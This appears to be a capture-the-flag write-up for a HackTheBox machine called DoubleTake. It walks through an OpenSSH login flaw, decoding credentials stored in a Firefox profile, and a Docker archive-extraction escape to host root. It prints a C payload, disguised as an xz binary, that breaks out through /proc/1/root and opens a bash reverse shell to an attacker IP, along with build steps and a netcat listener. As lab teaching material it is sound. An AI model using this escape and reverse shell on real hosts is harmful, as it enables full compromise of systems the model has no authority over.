---
title: DoubleTake
machine: DoubleTake
date: 2026-12-30
category: [HackTheBox, Linux]
tags: [CVE, Web, SSH, Docker]
difficulty: Easy
platform: HackTheBox
os: Linux
summary: DoubleTake is an easy rated box on Hack The Box
machine_url: https://app.hackthebox.com/machines/DoubleTake
achievement: https://labs.hackthebox.com/achievement/machine/1737280/1018
pinned: true
---

# Reconnaissance
### Nmap scan
```bash
# Nmap 7.993 scan initiated Tue Dec 29 21:10:35 2026 as: /usr/lib/nmap/nmap --privileged -sV -sC -vv --reason -oN nmap/tcp-common 10.129.248.123
Nmap scan report for 10.129.248.123
Host is up, received echo-reply ttl 63 (0.17s latency).
Scanned at 2026-12-29 21:10:36 +07 for 158s
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
| http-auth: 
| HTTP/1.1 401 UNAUTHORIZED\x0D
|_  Basic realm=Zentara
|_http-server-header: nginx/1.24.0 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET OPTIONS HEAD
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Dec 29 21:13:14 2026 -- 1 IP address (1 host up) scanned in 158.65 seconds
```
- 22/TCP: OpenSSH 10.6
- 80/TCP: nginx 1.24.0, enforcing Basic authentication against `Zentara` realm.
### SSH auth check
```bash
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ ssh root@10.129.248.123            
The authenticity of host '10.129.248.123 (10.129.248.123)' can't be established.
ED25519 key fingerprint is: SHA256:u2EVHZXSTdAQE5JLXm4b4V9tOPC/AcVad5rvjvfDHNc
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.248.123' (ED25519) to the list of known hosts.
root@10.129.248.123's password: 
Permission denied, please try again.
root@10.129.248.123's password: 
Permission denied, please try again.
root@10.129.248.123's password: 
root@10.129.248.123: Permission denied (publickey,password,keyboard-interactive).
```
SSH allows `publickey`, `password` and `keyboard-interactive` authentication.
### Web enumeration
```bash
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.248.123/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

agents                  [Status: 401, Size: 0, Words: 1, Lines: 1, Duration: 67ms]
deploy                  [Status: 401, Size: 0, Words: 1, Lines: 1, Duration: 62ms]
docs                    [Status: 401, Size: 0, Words: 1, Lines: 1, Duration: 129ms]
files                   [Status: 401, Size: 0, Words: 1, Lines: 1, Duration: 78ms]
settings                [Status: 401, Size: 0, Words: 1, Lines: 1, Duration: 83ms]
status                  [Status: 401, Size: 0, Words: 1, Lines: 1, Duration: 66ms]
usage                   [Status: 401, Size: 0, Words: 1, Lines: 1, Duration: 79ms]
```
# Getting Foothold
The OpenSSH version 10.6 has the known authentication flaws that affects any accounts that have a password field as `*` ([CVE-2026-123158](https://www.cve.org/CVERecord?id=CVE-2026-123158)).
The SSH server allows password based authentication, which is now left us with enumerating which user can be exploited. The advisory also lists possible accounts that might be vulnerable, including:
```
    root, which ships as root:* in the base image since about Alpine 3.16. OpenSSH’s default PermitRootLogin prohibit-password protects root, so root is only reachable if PermitRootLogin yes is set. That does not help if another account that can log in is able to become root, for example through doas.
    Any key-only user created with adduser without a password, or with usermod -p '*'.
    Users coming from a directory service through musl-nscd (nslcd, winbind, sssd), since they have no shadow entry.
    The alpine user in the official tiny-cloud images (see below).
```
Trying `root` gets no result, however:
```bash
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ ssh alpine@10.129.248.123
alpine@10.129.248.123's password: 
Permission denied, please try again.
alpine@10.129.248.123's password: 
Welcome to Alpine!

The Alpine Wiki contains a large amount of how-to guides and general
information about administrating Alpine systems.
See <https://wiki.alpinelinux.org/>.

You can setup the system with the command: setup-alpine

You may change this message by editing /etc/motd.

7f906e0ee8ec:~$ whoami
alpine
```
`alpine` is vulnerable and gives me the foothold.
# Privilege Escalation
## Escalating to bob
Enumerating `alpine`'s home directory, I noticed a `.mozilla` folder:
```bash
7f906e0ee8ec:~/.mozilla/firefox/zentara.default$ ls -la 
total 88
drwxr-sr-x    2 alpine   alpine        4096 Nov 10 20:15 .
drwxr-sr-x    3 alpine   alpine        4096 Nov 10 20:15 ..
-rw-------    1 alpine   alpine       28672 Nov 10 20:15 cert9.db
-rw-------    1 alpine   alpine       36864 Nov 10 20:15 key4.db
-rw-r--r--    1 alpine   alpine         487 Nov 10 20:15 logins.json
-rw-------    1 alpine   alpine         456 Nov 10 20:15 pkcs11.txt
-rw-r--r--    1 alpine   alpine         182 Nov 10 20:15 prefs.js
-rw-r--r--    1 alpine   alpine           2 Nov 10 20:15 signedInUser.json
7f906e0ee8ec:~/.mozilla/firefox/zentara.default$ cat logins.json 
{"nextId":2,"logins":[{"id":1,"hostname":"http://172.17.0.1","httpRealm":"Zentara","formActionOrigin":null,"usernameField":"","passwordField":"","encryptedUsername":"Ym9i","encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==","guid":"{a1b2c3d4-e5f6-7890-abcd-ef1234567890}","encType":0,"timeCreated":1730000000000,"timeLastUsed":1730900000000,"timePasswordChanged":1730000000000,"timesUsed":14}],"potentiallyVulnerablePasswords":[],"dismissedBreachAlertsByLoginGUID":{},"version":3}7f906e0ee8ec:~/.mozilla/firefox/zentara.default$
```
decode the base64-encoded username and password pair:
```bash
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ echo -n "Ym9i" | base64 -d 
bob

┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ echo -n "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==" | base64 -d 
CorrectHorseBatteryStaple

┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ ssh bob@10.129.248.123      
bob@10.129.248.123's password: 
Welcome to Alpine!

The Alpine Wiki contains a large amount of how-to guides and general
information about administrating Alpine systems.
See <https://wiki.alpinelinux.org/>.

You can setup the system with the command: setup-alpine

You may change this message by editing /etc/motd.

7f906e0ee8ec:~$ whoami
bob
```
Got SSH as `bob`.
## Escalating to root
With the collected credentials I was able to authenticate to the web service on 80/TCP.
It's a workspace deployed in a docker container with Docker version `29.5.0`:
![](/images/doubletake/Pasted-image-20261230103044.png)
This Docker version has an RCE vulnerability linked to CVE-2026-41567.
### [CVE-2026-41567](https://github.com/moby/moby/security/advisories/GHSA-x86f-5xw2-fm2r)
Brief summary on the vulnerability (as in the advisory):
```
the daemon decompresses them using external system binaries. Due to incorrect ordering of operations, these binaries are resolved from the container's filesystem rather than the host's. A container image that includes a trojanized decompression binary can achieve code execution as the daemon process whenever a compressed archive is uploaded to that container.
```
So either via `docker cp -` or by calling the `PUT /containers/{id}/archive`, the daemon failed to resolve the path correctly, ending up using decompressing binary inside the container to execute instead.
```
When Daemon.containerExtractToDir processes an uploaded archive, dockerd first switches its filesystem root into the container's filesystem using cfs.RunInFS (chroot/filesystem switch) before decompressing the archive.
```
The vulnerability's root cause is that the daemon switches its filesystem root into the container's filesystem before resolving the binary location being used for decompression.
### Exploitation
Checking the service's api documentation, we see that the `/deploy` endpoint forwards the archive using the vulnerable `PUT /containers/<container_name>/archive`:
![](/images/doubletake/Pasted-image-20261230002630.png)
Now the job is to setup the malicious `xz` binary inside the container that the daemon will execute.
One thing to notice from the CVE:
```
Because it is a child of dockerd, it inherits host root UID, full host capabilities (CAP_SYS_ADMIN, CAP_SYS_CHROOT, etc.), and the host's PID namespace—but its filesystem root (/) was changed to the container's root by cfs.RunInFS.
```
So while it's executing with full host capabilities, its filesystem still being limited to the container's root. However, the `namespace` is not being isolated, which means we can see and mount the host's root pid to escape the file system root limitation:
```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
        "bash -i >& /dev/tcp/<ATTACK-IP>/44444 0>&1", NULL);
    return 1;
}
```
This script mounts and change the current root filesystem to the host root filesystem via `/proc/1/root`.
Compile the binary, and use `tar` to create an archive retaining the relative path of the binary:
```bash
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ gcc -static -o xz xz.c
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ mkdir -p pkg/usr/bin/xz
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ cp xz pkg/usr/bin/xz
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ cd pkg
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake/pkg]
└─$ tar cf ../plant.tar usr/bin/xz
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake/pkg]
└─$ cd ..
```
Overwrite the existing `xz` binary in the container by deploying the archive:
![](/images/doubletake/Pasted-image-20261230105018.png)
```bash
7f906e0ee8ec:~$ ls -la /usr/bin/xz
-rwxrwxr-x    1 alpine   alpine      764192 Dec 30 03:18 /usr/bin/xz
```
And then we can trigger the execution by deploying a normal archive:
![](/images/doubletake/Pasted-image-20261230105224.png)
Open listener to catch the reverse shell as root:
```bash
┌──(joichiro㉿joichiro)-[~/Labs/HackTheBox/DoubleTake]
└─$ nc -lvnp 44444
listening on [any] 44444 ...
connect to [10.10.14.211] from (UNKNOWN) [10.129.248.123] 57326
bash: cannot set terminal process group (1371): Inappropriate ioctl for device
bash: no job control in this shell
root@doubletake:/# whoami
whoami
root
root@doubletake:/# 
```
